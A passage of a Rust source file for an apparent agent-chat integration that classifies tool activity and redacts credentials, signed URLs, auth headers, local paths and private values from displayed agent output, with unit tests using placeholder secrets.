use crate::ActivitySemanticKind;
use crate::shell_parts::shell_parts;

pub const WORKING_STATUS: &str = "Working...";

#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub enum VisibilityMode {
    #[default]
    Normal,
    Verbose,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum ActivityKind {
    Looking,
    Editing,
    Executing,
    RunningChecks,
    WaitingForApproval,
    ChecksFailed,
    ActivityFailed,
    Stopping,
    Retrying,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct NativeToolActivity {
    pub kind: ActivitySemanticKind,
    pub title: &'static str,
}

/// Converts native tool identifiers or provider titles into bounded semantic
/// activity. The provider string is used only for classification and is never
/// returned, so tool arguments or provider-specific identifiers cannot cross
/// the visible activity boundary.
pub fn native_tool_activity(
    provider_label: &str,
    fallback_kind: ActivitySemanticKind,
) -> NativeToolActivity {
    let normalized = provider_label
        .chars()
        .take(128)
        .map(|character| {
            if character.is_ascii_alphanumeric() {
                character.to_ascii_lowercase()
            } else {
                ' '
            }
        })
        .collect::<String>();
    let words = normalized.split_whitespace().collect::<Vec<_>>();
    let has = |word: &str| words.contains(&word);

    if has("search") && (has("message") || has("messages")) {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Search,
            title: "Searching Inline messages",
        };
    }
    if has("current") && has("context") {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Read,
            title: "Reading Inline context",
        };
    }
    if has("search") && (has("chat") || has("chats")) {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Search,
            title: "Searching Inline chats",
        };
    }
    if has("get") && (has("message") || has("messages") || has("history")) {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Read,
            title: "Reading Inline messages",
        };
    }
    if has("get") && has("chat") {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Read,
            title: "Reading an Inline chat",
        };
    }
    if has("get") && (has("reaction") || has("reactions")) {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Read,
            title: "Reading message reactions",
        };
    }
    if has("list") && (has("pin") || has("pins")) {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Read,
            title: "Reading pinned messages",
        };
    }
    if has("create") && has("chat") {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Other,
            title: "Creating an Inline chat",
        };
    }
    if has("add") && (has("reaction") || has("reactions")) {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Other,
            title: "Adding a reaction",
        };
    }
    if has("remove") && (has("reaction") || has("reactions")) {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Other,
            title: "Removing a reaction",
        };
    }
    if has("unpin") && (has("message") || has("messages")) {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Other,
            title: "Unpinning a message",
        };
    }
    if has("pin") && (has("message") || has("messages")) {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Other,
            title: "Pinning a message",
        };
    }
    if has("edit") && has("own") && (has("message") || has("messages")) {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Edit,
            title: "Editing an Inline message",
        };
    }
    if has("return") && has("attachment") {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Other,
            title: "Returning an attachment",
        };
    }
    if has("request") && has("secret") {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Other,
            title: "Asking for a key",
        };
    }
    if has("show") && has("picture") {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Other,
            title: "Showing a picture",
        };
    }
    if has("update") && has("bot") && has("profile") {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Other,
            title: "Updating the bot profile",
        };
    }
    if has("set") && has("presence") {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Other,
            title: "Updating bot presence",
        };
    }
    if has("search") && has("web") {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Search,
            title: "Searching the web",
        };
    }
    if has("switch") && has("mode") {
        return NativeToolActivity {
            kind: ActivitySemanticKind::Other,
            title: "Changing agent mode",
        };
    }

    if fallback_kind == ActivitySemanticKind::Other {
        if has("read") || has("open") || has("view") {
            return NativeToolActivity {
                kind: ActivitySemanticKind::Read,
                title: "Reading files",
            };
        }
        if has("write") || has("edit") || has("patch") || has("apply") {
            return NativeToolActivity {
                kind: ActivitySemanticKind::Edit,
                title: "Updating files",
            };
        }
        if has("delete") || has("remove") {
            return NativeToolActivity {
                kind: ActivitySemanticKind::Delete,
                title: "Deleting files",
            };
        }
        if has("move") || has("rename") {
            return NativeToolActivity {
                kind: ActivitySemanticKind::Move,
                title: "Moving files",
            };
        }
        if has("search") || has("grep") || has("glob") || has("find") || has("list") {
            return NativeToolActivity {
                kind: ActivitySemanticKind::Search,
                title: "Searching the project",
            };
        }
        if has("fetch") || has("download") || has("browser") || has("url") || has("http") {
            return NativeToolActivity {
                kind: ActivitySemanticKind::Fetch,
                title: "Fetching web content",
            };
        }
        if has("execute")
            || has("run")
            || has("shell")
            || has("bash")
            || has("terminal")
            || has("command")
        {
            return NativeToolActivity {
                kind: ActivitySemanticKind::Execute,
                title: "Running command",
            };
        }
        if has("think") || has("plan") || has("reason") {
            return NativeToolActivity {
                kind: ActivitySemanticKind::Think,
                title: "Thinking",
            };
        }
    }

    NativeToolActivity {
        kind: fallback_kind,
        title: semantic_activity_title(fallback_kind),
    }
}

pub fn semantic_activity_title(kind: ActivitySemanticKind) -> &'static str {
    match kind {
        ActivitySemanticKind::Read => "Reading files",
        ActivitySemanticKind::Edit => "Updating files",
        ActivitySemanticKind::Delete => "Deleting files",
        ActivitySemanticKind::Move => "Moving files",
        ActivitySemanticKind::Search => "Searching the project",
        ActivitySemanticKind::Execute => "Running command",
        ActivitySemanticKind::Think => "Thinking",
        ActivitySemanticKind::Fetch => "Fetching web content",
        ActivitySemanticKind::Other => "Using an agent tool",
    }
}

const MAX_COMMAND_BYTES: usize = 512;

pub fn sanitize_visible_command(value: &str) -> Option<String> {
    let flattened = sanitize_visible_text(value)
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ");
    if flattened.is_empty() {
        return None;
    }
    Some(truncate_with_ellipsis(
        &redact_sensitive_command_arguments(&flattened),
        MAX_COMMAND_BYTES,
    ))
}

/// Sanitizes multiline provider text before it is copied into an Inline
/// transcript. This preserves Markdown whitespace while applying the same
/// credential, signed-URL, and local-path redaction used for visible commands.
pub fn sanitize_visible_transcript(value: &str) -> Option<String> {
    sanitize_multiline_text(value, true, false)
}

/// Sanitizes diagnostic prose. Unlike command transcripts, a bare word such
/// as `token` is not an assignment: `No token found` must remain actionable.
/// Explicit assignments, headers, flags, URLs, and paths use the same scrubber.
pub fn sanitize_diagnostic_text(value: &str) -> Option<String> {
    sanitize_multiline_text(value, false, false)
}

/// Agent work shown in a chat: secrets are redacted (credential assignments,
/// auth headers, secret flags, URL passwords and secret-named query values),
/// while paths and ordinary URLs stay as written, as Claude Code, Codex,
/// OpenCode and t3code show them.
pub fn sanitize_shared_output(value: &str) -> Option<String> {
    sanitize_multiline_text(value, false, true)
}

/// A shell command someone is asked to approve. Secrets are hidden as in
/// [`sanitize_shared_output`], but hiding ends where something else runs: at
/// the next command, redirection or substitution, and at the end of the quoted
/// string that holds the secret. `-u` hides only a login.
pub fn sanitize_shared_command(value: &str) -> Option<String> {
    let sanitized = sanitize_visible_text(value);
    let mut shown = String::with_capacity(sanitized.len());
    for part in shell_parts(&sanitized) {
        for (number, line) in part.text.split_inclusive('\n').enumerate() {
            let content = line.strip_suffix('\n').unwrap_or(line);
            // Only a quoted string goes on over several lines of a part.
            let scope = if part.inside || number > 0 {
                Scope::QuotedText
            } else {
                Scope::Command
            };
            shown.push_str(&redact_sensitive_transcript_line(
                content, false, true, scope,
            ));
            shown.push_str(&line[content.len()..]);
        }
    }
    let shown = shown.trim_matches('\n');
    (!shown.trim().is_empty()).then(|| shown.to_string())
}

/// What a line being redacted is.
#[derive(Clone, Copy, PartialEq)]
enum Scope {
    /// Output or prose.
    Text,
    /// A part of a shell command.
    Command,
    /// A part of a shell command that starts within a quoted string or a
    /// here-document.
    QuotedText,
}

fn sanitize_multiline_text(
    value: &str,
    redact_bare_values: bool,
    keep_locations: bool,
) -> Option<String> {
    let sanitized = sanitize_visible_text(value);
    let redacted = sanitized
        .split('\n')
        .map(|line| {
            redact_sensitive_transcript_line(line, redact_bare_values, keep_locations, Scope::Text)
        })
        .collect::<Vec<_>>()
        .join("\n");
    let redacted = redacted.trim_matches('\n');
    (!redacted.trim().is_empty()).then(|| redacted.to_string())
}

fn redact_sensitive_transcript_line(
    line: &str,
    redact_bare_values: bool,
    keep_locations: bool,
    scope: Scope,
) -> String {
    let line = redact_command_arguments(line, redact_bare_values, keep_locations, scope);
    let mut shown = String::with_capacity(line.len());
    let mut rest = line.as_str();
    while let Some((start, end)) = named_value(rest, scope) {
        shown.push_str(&rest[..start]);
        shown.push_str(" [redacted]");
        rest = &rest[end..];
        // The closing quote goes along, or it would open a string in the rest.
        if rest.starts_with(['\'', '"']) {
            shown.push_str(&rest[..1]);
            rest = &rest[1..];
        }
    }
    shown + rest
}

/// The first value in `line` that follows a sensitive name and is still shown:
/// where it starts, and where hiding it ends.
fn named_value(line: &str, scope: Scope) -> Option<(usize, usize)> {
    for (separator_index, separator) in line
        .char_indices()
        .filter(|(_, character)| matches!(character, ':' | '='))
    {
        let name_end = line[..separator_index].trim_end().len();
        let name_start = line[..name_end]
            .char_indices()
            .rev()
            .find_map(|(index, character)| {
                matches!(character, ' ' | '\t' | '{' | '[' | '(' | ',')
                    .then_some(index + character.len_utf8())
            })
            .unwrap_or(0);
        let name = line[name_start..name_end].trim_matches(['\'', '"', '`']);
        if !standalone_sensitive_assignment_name(name) {
            continue;
        }
        // A shell word `KEY=value` the word pass already redacted whole: the
        // rest of the line (a command's other arguments) stays. A
        // `name: value` line hides everything after the name, as a passphrase
        // can hold spaces.
        let start = separator_index + separator.len_utf8();
        let value = &line[start..];
        // Nothing before the substitution or operator that ends this part.
        if scope != Scope::Text && value.trim_matches(['\'', '"', '`', ' ']).is_empty() {
            continue;
        }
        if separator == '='
            && name_end == separator_index
            && value
                .trim_start_matches(['\'', '"', '`'])
                .starts_with("[redacted")
        {
            continue;
        }
        let end = match scope {
            Scope::Text => line.len(),
            Scope::Command => {
                closing_quote(line, separator_index).unwrap_or_else(|| line.trim_end().len())
            }
            Scope::QuotedText => line.trim_end().len(),
        };
        return Some((start, end));
    }
    None
}

/// Where the quoted string around `place` ends, if there is one.
fn closing_quote(line: &str, place: usize) -> Option<usize> {
    let mut quote = None;
    let mut escaped = false;
    for (index, character) in line.char_indices() {
        match character {
            _ if escaped => escaped = false,
            '\\' if quote != Some('\'') => escaped = true,
            _ if quote == Some(character) => {
                if index > place {
                    return Some(index);
                }
                quote = None;
            }
            '\'' | '"' if quote.is_none() => {
                if index > place {
                    return None;
                }
                quote = Some(character);
            }
            _ => {}
        }
    }
    None
}

fn redact_sensitive_command_arguments(command: &str) -> String {
    redact_command_arguments(command, true, false, Scope::Text)
}

/// Whether the words before a `-u` name a program that takes a login there.
fn takes_login(words: &[(usize, &str)]) -> bool {
    words.iter().any(|(_, word)| {
        let name = word.rsplit('/').next().unwrap_or(word);
        matches!(name, "curl" | "http" | "https" | "wget" | "xh")
    })
}

fn redact_command_arguments(
    command: &str,
    redact_bare_values: bool,
    keep_locations: bool,
    scope: Scope,
) -> String {
    const SECRET_FLAGS: &[&str] = &[
        "--access-token",
        "--api-key",
        "--authorization",
        "--oauth2-bearer",
        "--password",
        "--proxy-user",
        "--refresh-token",
        "--secret",
        "--token",
        "--user",
        "-u",
    ];
    let mut output = Vec::new();
    let mut redact_next = false;
    let mut inspect_header_next = false;
    let mut redact_header_tail = 0_usize;
    let mut sensitive_key_waiting_for_separator = false;
    let words = shellish_command_words(command);
    for (position, (_, original)) in words.iter().enumerate() {
        let token = original.to_string();
        if redact_next || redact_header_tail > 0 {
            redact_next = false;
            redact_header_tail = redact_header_tail.saturating_sub(1);
            output.push("[redacted]".to_string());
            continue;
        }
        if sensitive_key_waiting_for_separator {
            sensitive_key_waiting_for_separator = false;
            let separator_token = token.trim_matches(['\'', '"', '`']);
            if let Some(separator) = separator_token
                .chars()
                .next()
                .filter(|separator| matches!(separator, ':' | '='))
            {
                let remainder =
                    separator_token[separator.len_utf8()..].trim_matches(['\'', '"', '`']);
                if remainder.is_empty() {
                    output.push(token);
                    redact_next = true;
                } else {
                    output.push(format!("{separator}[redacted]"));
                }
                continue;
            }
            if redact_bare_values {
                output.push("[redacted]".to_string());
                continue;
            }
        }
        if inspect_header_next {
            inspect_header_next = false;
            if sensitive_header_value(&token).is_some() {
                output.push("[redacted]".to_string());
                continue;
            }
        }
        let normalized = token.trim_matches(['\'', '"', '`']).to_ascii_lowercase();
        if SECRET_FLAGS.contains(&normalized.as_str())
            || normalized
                .strip_prefix("--")
                .is_some_and(standalone_sensitive_assignment_name)
        {
            // `-u` is `--set-upstream` to git and `unbuffered` to Python: in
            // a command someone is asked about, only a login is hidden.
            redact_next = scope == Scope::Text
                || normalized != "-u"
                || takes_login(&words[..position])
                || words
                    .get(position + 1)
                    .is_some_and(|(_, value)| value.contains(':'));
            output.push(token);
            continue;
        }
        if matches!(normalized.as_str(), "-h" | "--header") {
            inspect_header_next = true;
            output.push(token);
            continue;
        }
        if normalized.starts_with("-h")
            && !normalized.starts_with("--")
            && normalized.len() > 2
            && sensitive_header_value(&token[2..]).is_some()
        {
            output.push(format!("{}[redacted]", &token[..2]));
            continue;
        }
        if normalized.starts_with("-u")
            && !normalized.starts_with("--")
            && normalized.len() > 2
            && (scope == Scope::Text || takes_login(&words[..position]) || normalized.contains(':'))
        {
            output.push(format!("{}[redacted]", &token[..2]));
            continue;
        }
        let redacted_url = redact_url(&token, keep_locations);
        if redacted_url != token {
            output.push(redacted_url);
            continue;
        }
        if let Some((flag, value)) = token.split_once('=') {
            let normalized_flag = flag.trim_matches(['\'', '"', '`']).to_ascii_lowercase();
            if SECRET_FLAGS.contains(&normalized_flag.as_str())
                || sensitive_assignment_name(flag)
                || (normalized_flag == "--header" && sensitive_header_value(value).is_some())
            {
                // `KEY= value`: the value is the next word.
                if value.trim_matches(['\'', '"', '`']).is_empty() {
                    output.push(token);
                    redact_next = true;
                } else {
                    // `'KEY=value'` keeps its closing quote.
                    let quote = flag
                        .chars()
                        .next()
                        .filter(|quote| matches!(quote, '\'' | '"') && value.ends_with(*quote))
                        .map(String::from)
                        .unwrap_or_default();
                    output.push(format!("{flag}=[redacted]{quote}"));
                }
                continue;
            }
        }
        if standalone_sensitive_assignment_name(&token) {
            sensitive_key_waiting_for_separator = true;
            output.push(token);
            continue;
        }
        if let Some(tail) = sensitive_header_value(&token) {
            redact_header_tail = tail;
            output.push(if tail == 0 {
                "[redacted-header]".to_string()
            } else {
                token
            });
            continue;
        }
        let token = redact_url(&token, keep_locations);
        output.push(if keep_locations {
            token
        } else {
            redact_absolute_local_path(&token)
        });
    }
    // Each word has exactly one replacement. Keep the original separators so
    // prose, nested lists, indented code, and Markdown hard breaks survive.
    let mut redacted = String::with_capacity(command.len());
    let mut cursor = 0;
    for ((start, original), replacement) in words.into_iter().zip(output) {
        redacted.push_str(&command[cursor..start]);
        redacted.push_str(&replacement);
        cursor = start + original.len();
    }
    redacted.push_str(&command[cursor..]);
    redacted
}

fn sensitive_header_value(value: &str) -> Option<usize> {
    let normalized = value.trim_matches(['\'', '"', '`']).to_ascii_lowercase();
    for (name, trailing_words) in [
        ("authorization", 2),
        ("proxy-authorization", 2),
        ("cookie", 1),
        ("set-cookie", 1),
        ("password", 1),
        ("secret", 1),
        ("token", 1),
        ("access-token", 1),
        ("refresh-token", 1),
        ("api-key", 1),
        ("x-api-key", 1),
        ("x-auth-token", 1),
    ] {
        let prefix = format!("{name}:");
        if normalized == prefix {
            return Some(trailing_words);
        }
        if normalized.starts_with(&prefix) {
            let remainder = &normalized[prefix.len()..];
            if matches!(name, "authorization" | "proxy-authorization")
                && matches!(remainder, "basic" | "bearer" | "token")
            {
                return Some(1);
            }
            return Some(0);
        }
    }
    if let Some((name, remainder)) = normalized.split_once(':') {
        let name = name.trim_matches(|character| {
            matches!(character, '\'' | '"' | '`' | '{' | '[' | '(' | ',' | ' ')
        });
        let name = name.trim_end_matches(['\'', '"', '`']);
        if sensitive_assignment_name(name) {
            let remainder = remainder.trim_matches(|character| {
                matches!(character, '\'' | '"' | '`' | '}' | ']' | ')' | ',' | ' ')
            });
            return Some(usize::from(remainder.is_empty()));
        }
    }
    None
}

fn shellish_command_words(command: &str) -> Vec<(usize, &str)> {
    let mut words = Vec::new();
    let mut start = None;
    let mut quote = None;
    let mut escaped = false;
    for (index, character) in command.char_indices() {
        if escaped {
            escaped = false;
            continue;
        }
        if character == '\\' {
            start.get_or_insert(index);
            escaped = true;
            continue;
        }
        if let Some(active_quote) = quote {
            if character == active_quote {
                quote = None;
            }
            continue;
        }
        if matches!(character, '\'' | '"') {
            quote = Some(character);
            start.get_or_insert(index);
        } else if character.is_whitespace() {
            if let Some(start) = start.take() {
                words.push((start, &command[start..index]));
            }
        } else {
            start.get_or_insert(index);
        }
    }
    if let Some(start) = start {
        words.push((start, &command[start..]));
    }
    words
}

fn redact_absolute_local_path(token: &str) -> String {
    if parse_url_span(token).is_some() {
        return token.to_string();
    }
    let boundary_before = |index: usize| {
        index == 0
            || token[..index].chars().next_back().is_some_and(|previous| {
                matches!(
                    previous,
                    '=' | ':' | '@' | '\'' | '"' | '`' | '(' | '[' | '{' | '>' | '<'
                )
            })
    };
    let path_start = token
        .find("file:///")
        .into_iter()
        .chain(
            token
                .match_indices("\\\\")
                .filter_map(|(index, _)| boundary_before(index).then_some(index)),
        )
        .chain(token.char_indices().filter_map(|(index, character)| {
            let suffix = &token[index..];
            // A closing HTML tag is prose syntax, not an absolute path.
            // Paths such as </Users/alice> still fail this tag-name check.
            let closing_tag = character == '/'
                && token[..index].ends_with('<')
                && suffix[1..].split_once('>').is_some_and(|(name, _)| {
                    name.starts_with(|c: char| c.is_ascii_alphabetic())
                        && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '-')
                });
            // A backticked single word such as `/login` is a slash command.
            // Paths such as `/Users` and `/tmp/private` still fail this check.
            let slash_command = character == '/'
                && token[..index].ends_with('`')
                && suffix[1..].split_once('`').is_some_and(|(name, _)| {
                    name.starts_with(|c: char| c.is_ascii_lowercase())
                        && name
                            .chars()
                            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '-')
                });
            ((character == '/' && boundary_before(index) && !closing_tag && !slash_command)
                || (character == '~' && suffix.starts_with("~/") && boundary_before(index))
                || (character.is_ascii_alphabetic()
                    && suffix
                        .as_bytes()
                        .get(1..3)
                        .is_some_and(|next| matches!(next, [b':', b'/'] | [b':', b'\\']))
                    && boundary_before(index)))
            .then_some(index)
        }))
        .min();
    let Some(path_start) = path_start else {
        return token.to_string();
    };
    let suffix_start = token[path_start..]
        .char_indices()
        .rev()
        .find_map(|(offset, character)| {
            (!matches!(character, '\'' | '"' | '`' | ')' | ']' | '}' | ',' | ';'))
                .then_some(path_start + offset + character.len_utf8())
        })
        .unwrap_or(path_start);
    format!(
        "{}[local-path]{}",
        &token[..path_start],
        &token[suffix_start..]
    )
}

fn sensitive_assignment_name(name: &str) -> bool {
    // Providers use snake_case, kebab-case, camelCase and uppercase keys.
    // Compare their compact spelling so opaque values cannot evade redaction.
    let normalized = name
        .chars()
        .filter(|character| character.is_ascii_alphanumeric())
        .map(|character| character.to_ascii_lowercase())
        .collect::<String>();
    [
        "apikey",
        "authorization",
        "password",
        "secret",
        "token",
        "accesskey",
        "privatekey",
        "cookie",
        "otp",
    ]
    .iter()
    .any(|component| normalized.ends_with(component))
        || normalized.contains("secret")
        || normalized.contains("password")
        || normalized.contains("credential")
}

fn standalone_sensitive_assignment_name(name: &str) -> bool {
    let name = name.trim_matches(|character| {
        matches!(
            character,
            '\'' | '"' | '`' | '{' | '}' | '[' | ']' | '(' | ')' | ',' | ' '
        )
    });
    !name.is_empty()
        && name
            .chars()
            .all(|character| character.is_ascii_alphanumeric() || matches!(character, '_' | '-'))
        && sensitive_assignment_name(name)
}

fn redact_url(token: &str, keep_locations: bool) -> String {
    if keep_locations {
        redact_url_secrets(token)
    } else {
        redact_url_credentials(token)
    }
}

/// Whether a URL query or fragment parameter carries a secret.
fn secret_url_parameter(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    // Signed URLs name their signature per provider (`X-Amz-Signature`,
    // `X-Goog-Signature`, `sig`).
    sensitive_assignment_name(name)
        || lower.ends_with("signature")
        || matches!(
            lower.as_str(),
            "key" | "sig" | "code" | "auth" | "x-amz-credential" | "x-amz-security-token"
        )
}

/// A URL with only its secrets removed: the password, and the values of
/// query and fragment parameters named like secrets (`token`, `api_key`,
/// signatures). OAuth implicit flows return `#access_token=…`.
fn redact_url_secrets(token: &str) -> String {
    let Some((start, url_end, mut parsed)) = parse_url_span(token) else {
        return token.to_string();
    };
    let mut changed = false;
    if parsed.password().is_some() {
        let _ = parsed.set_password(None);
        changed = true;
    }
    if parsed.query().is_some() {
        let pairs: Vec<(String, String)> = parsed
            .query_pairs()
            .map(|(name, value)| (name.into_owned(), value.into_owned()))
            .collect();
        let secret = secret_url_parameter;
        if pairs.iter().any(|(name, _)| secret(name)) {
            let mut query = parsed.query_pairs_mut();
            query.clear();
            for (name, value) in &pairs {
                query.append_pair(name, if secret(name) { "[redacted]" } else { value });
            }
            drop(query);
            changed = true;
        }
    }
    if let Some(fragment) = parsed.fragment().filter(|fragment| fragment.contains('=')) {
        let pairs: Vec<(String, String)> = url::form_urlencoded::parse(fragment.as_bytes())
            .map(|(name, value)| (name.into_owned(), value.into_owned()))
            .collect();
        if pairs.iter().any(|(name, _)| secret_url_parameter(name)) {
            let mut redacted = url::form_urlencoded::Serializer::new(String::new());
            for (name, value) in &pairs {
                let value = if secret_url_parameter(name) {
                    "[redacted]"
                } else {
                    value
                };
                redacted.append_pair(name, value);
            }
            parsed.set_fragment(Some(&redacted.finish()));
            changed = true;
        }
    }
    if !changed {
        return token.to_string();
    }
    format!("{}{}{}", &token[..start], parsed, &token[url_end..])
}

fn redact_url_credentials(token: &str) -> String {
    let Some((start, url_end, mut parsed)) = parse_url_span(token) else {
        return token.to_string();
    };
    if matches!(
        parsed.scheme(),
        "file" | "sqlite" | "vscode" | "vscode-insiders"
    ) {
        return format!("{}[local-path]{}", &token[..start], &token[url_end..]);
    }
    let sensitive = !parsed.username().is_empty()
        || parsed.password().is_some()
        || parsed.query().is_some()
        || parsed.fragment().is_some();
    if !sensitive {
        return token.to_string();
    }
    let _ = parsed.set_username("");
    let _ = parsed.set_password(None);
    parsed.set_query(None);
    parsed.set_fragment(None);
    format!(
        "{}{}?[redacted]{}",
        &token[..start],
        parsed,
        &token[url_end..]
    )
}

fn parse_url_span(token: &str) -> Option<(usize, usize, url::Url)> {
    let delimiter = token.find("://")?;
    let mut start = delimiter;
    for (index, character) in token[..delimiter].char_indices().rev() {
        if character.is_ascii_alphanumeric() || matches!(character, '+' | '-' | '.') {
            start = index;
        } else {
            break;
        }
    }
    if start == delimiter
        || !token[start..delimiter]
            .chars()
            .next()
            .is_some_and(|character| character.is_ascii_alphabetic())
    {
        return None;
    }
    let url_end = token[start..]
        .char_indices()
        .rev()
        .find_map(|(offset, character)| {
            (!matches!(character, '\'' | '"' | '`' | ')' | ']' | '}' | ',' | ';'))
                .then_some(start + offset + character.len_utf8())
        })
        .unwrap_or(start);
    let parsed = url::Url::parse(&token[start..url_end]).ok()?;
    Some((start, url_end, parsed))
}

fn truncate_with_ellipsis(value: &str, maximum_bytes: usize) -> String {
    if value.len() <= maximum_bytes {
        return value.to_string();
    }
    let maximum_content = maximum_bytes.saturating_sub('…'.len_utf8());
    let boundary = previous_char_boundary(value, maximum_content);
    format!("{}…", value[..boundary].trim_end())
}

fn previous_char_boundary(value: &str, maximum: usize) -> usize {
    let mut boundary = maximum.min(value.len());
    while boundary > 0 && !value.is_char_boundary(boundary) {
        boundary -= 1;
    }
    boundary
}

/// Removes terminal escape sequences and non-whitespace control characters
/// before text is published to native clients or assigned rich-text ranges.
pub fn sanitize_visible_text(value: &str) -> String {
    let mut output = String::with_capacity(value.len());
    let mut chars = value.chars().peekable();
    while let Some(character) = chars.next() {
        if character == '\u{1b}' {
            match chars.next() {
                Some('[') => {
                    for control in chars.by_ref() {
                        if ('\u{40}'..='\u{7e}').contains(&control) {
                            break;
                        }
                    }
                }
                Some(']') => {
                    let mut previous_escape = false;
                    for control in chars.by_ref() {
                        if control == '\u{7}' || (previous_escape && control == '\\') {
                            break;
                        }
                        previous_escape = control == '\u{1b}';
                    }
                }
                // nF escapes (`ESC ( B` from `tput sgr0`, charset and
                // line-attribute selections): intermediates, then one final
                // byte, all invisible.
                Some(intermediate) if ('\u{20}'..='\u{2f}').contains(&intermediate) => {
                    for control in chars.by_ref() {
                        if !('\u{20}'..='\u{2f}').contains(&control) {
                            break;
                        }
                    }
                }
                Some(_) | None => {}
            }
            continue;
        }
        match character {
            '\r' if chars.peek() == Some(&'\n') => {}
            '\n' | '\t' => output.push(character),
            control if control.is_control() => {}
            _ => output.push(character),
        }
    }
    hide_private_values(output)
}

/// What people typed into a private field, on this computer.
static PRIVATE_VALUES: std::sync::RwLock<Vec<String>> = std::sync::RwLock::new(Vec::new());
/// A shorter one, such as a code, is also part of other text.
const MIN_PRIVATE_VALUE: usize = 8;
const REDACTED: &str = "[redacted]";
/// Fewer bytes of one say nothing, and end other words too.
const MIN_BEGUN_VALUE: usize = 4;

/// From now on `value` shows as `[redacted]` in whatever agents write, run or
/// read here.
pub fn keep_private(value: &str) {
    let value = value.trim();
    if value.chars().count() < MIN_PRIVATE_VALUE {
        return;
    }
    let mut values = PRIVATE_VALUES.write().unwrap_or_else(|it| it.into_inner());
    if !values.iter().any(|known| known == value) {
        values.push(value.to_owned());
        // One can be the start of another.
        values.sort_by_key(|value| std::cmp::Reverse(value.len()));
    }
}

/// Text that still grows, without the start of a value at its end. A whole one
/// counts as such: some end as they start, and would lose only their end.
pub fn hide_begun_private_value(mut text: String) -> String {
    let values = PRIVATE_VALUES.read().unwrap_or_else(|it| it.into_inner());
    let begun = |value: &String| {
        let starts = value.char_indices().map(|(at, _)| at).chain([value.len()]);
        let mut starts = starts.rev().take_while(|at| *at >= MIN_BEGUN_VALUE);
        let length = starts.find(|at| text.ends_with(&value[..*at]))?;
        Some((length, length == value.len()))
    };
    if let Some((length, whole)) = values.iter().filter_map(begun).max() {
        text.truncate(text.len() - length);
        if whole {
            text.push_str(REDACTED);
        }
    }
    text
}

pub fn hide_private_values(mut text: String) -> String {
    let values = PRIVATE_VALUES.read().unwrap_or_else(|it| it.into_inner());
    for value in values.iter() {
        if text.contains(value) {
            text = text.replace(value, REDACTED);
        }
    }
    text
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_value_from_a_private_field_never_shows() {
        keep_private("q7Tz-private-9Lm\n");
        keep_private("q7Tz-private-9Lm-longer");
        keep_private("493817");
        keep_private("-----BEGIN KEY-----\nabcdef\n-----END KEY-----");
        for (text, shows) in [
            ("KEY is q7Tz-private-9Lm.", "KEY is [redacted]."),
            ("q7Tz-private-9Lm-longer", "[redacted]"),
            ("order 493817", "order 493817"),
        ] {
            assert_eq!(sanitize_visible_text(text), shows);
        }
        for (text, shows) in [
            ("KEY is q7Tz-pri", "KEY is "),
            ("KEY is q7T", "KEY is q7T"),
            ("KEY is q7Tz-private-9Lm", "KEY is [redacted]"),
            (
                "-----BEGIN KEY-----\nabcdef\n-----END KEY-----",
                "[redacted]",
            ),
            ("-----BEGIN KEY-----\nabcdef\n-----END KEY---", ""),
            ("q7Tz-private-9Lm-lon", ""),
            ("q7Tz-pri and on", "q7Tz-pri and on"),
        ] {
            assert_eq!(hide_begun_private_value(text.to_owned()), shows);
        }
        let output = sanitize_shared_output("ok\nq7Tz-private-9Lm\n").unwrap();
        assert!(!output.contains("q7Tz"), "{output}");
    }

    #[test]
    fn credential_naming_styles_are_scrubbed_in_commands_and_diagnostics() {
        for input in [
            "--providerApiKey opaque-private-value",
            "--apiKey 'opaque-private-value'",
            "--refreshToken=opaque-private-value",
            "-H 'xApiKey: opaque-private-value'",
            "--header 'refreshToken: opaque-private-value'",
            "--header=apiKey:opaque-private-value",
            r#"{"refreshToken":"opaque-private-value"}"#,
            "config.apiKey=opaque-private-value",
        ] {
            for redacted in [
                sanitize_visible_command(input),
                sanitize_diagnostic_text(input),
            ] {
                let redacted = redacted.expect("nonempty redacted text");
                assert!(
                    !redacted.contains("opaque-private-value"),
                    "{input}: {redacted}"
                );
                assert!(redacted.contains("redacted"), "{input}: {redacted}");
            }
        }
        assert_eq!(
            sanitize_diagnostic_text("No token found").as_deref(),
            Some("No token found")
        );
    }

    #[test]
    fn diagnostics_keep_backticked_slash_commands_but_redact_paths() {
        let message = "Claude is not authenticated; run `claude` and `/login`, then retry";
        assert_eq!(sanitize_diagnostic_text(message).as_deref(), Some(message));

        for path in [
            "`/Users`",
            "`/Users/alice`",
            "`/tmp/private`,",
            "`/login/private`",
            "`/private.txt`",
            "/login",
        ] {
            let redacted = sanitize_diagnostic_text(path).expect("nonempty redacted text");
            assert!(redacted.contains("[local-path]"), "{path}: {redacted}");
        }
    }

    #[test]
    fn visible_commands_redact_secret_flags_assignments_and_signed_urls() {
        let command = sanitize_visible_command(
            "TOKEN=private deploy --api-key secret --refresh-token=other /Users/alice/dev/inline/src/main.rs --cwd=/private/tmp/project file:///Users/alice/secret https://example.com/file?signature=private relative/path.rs",
        )
        .expect("visible command");
        assert!(command.contains("TOKEN=[redacted]"));
        assert!(command.contains("--api-key [redacted]"));
        assert!(command.contains("--refresh-token=[redacted]"));
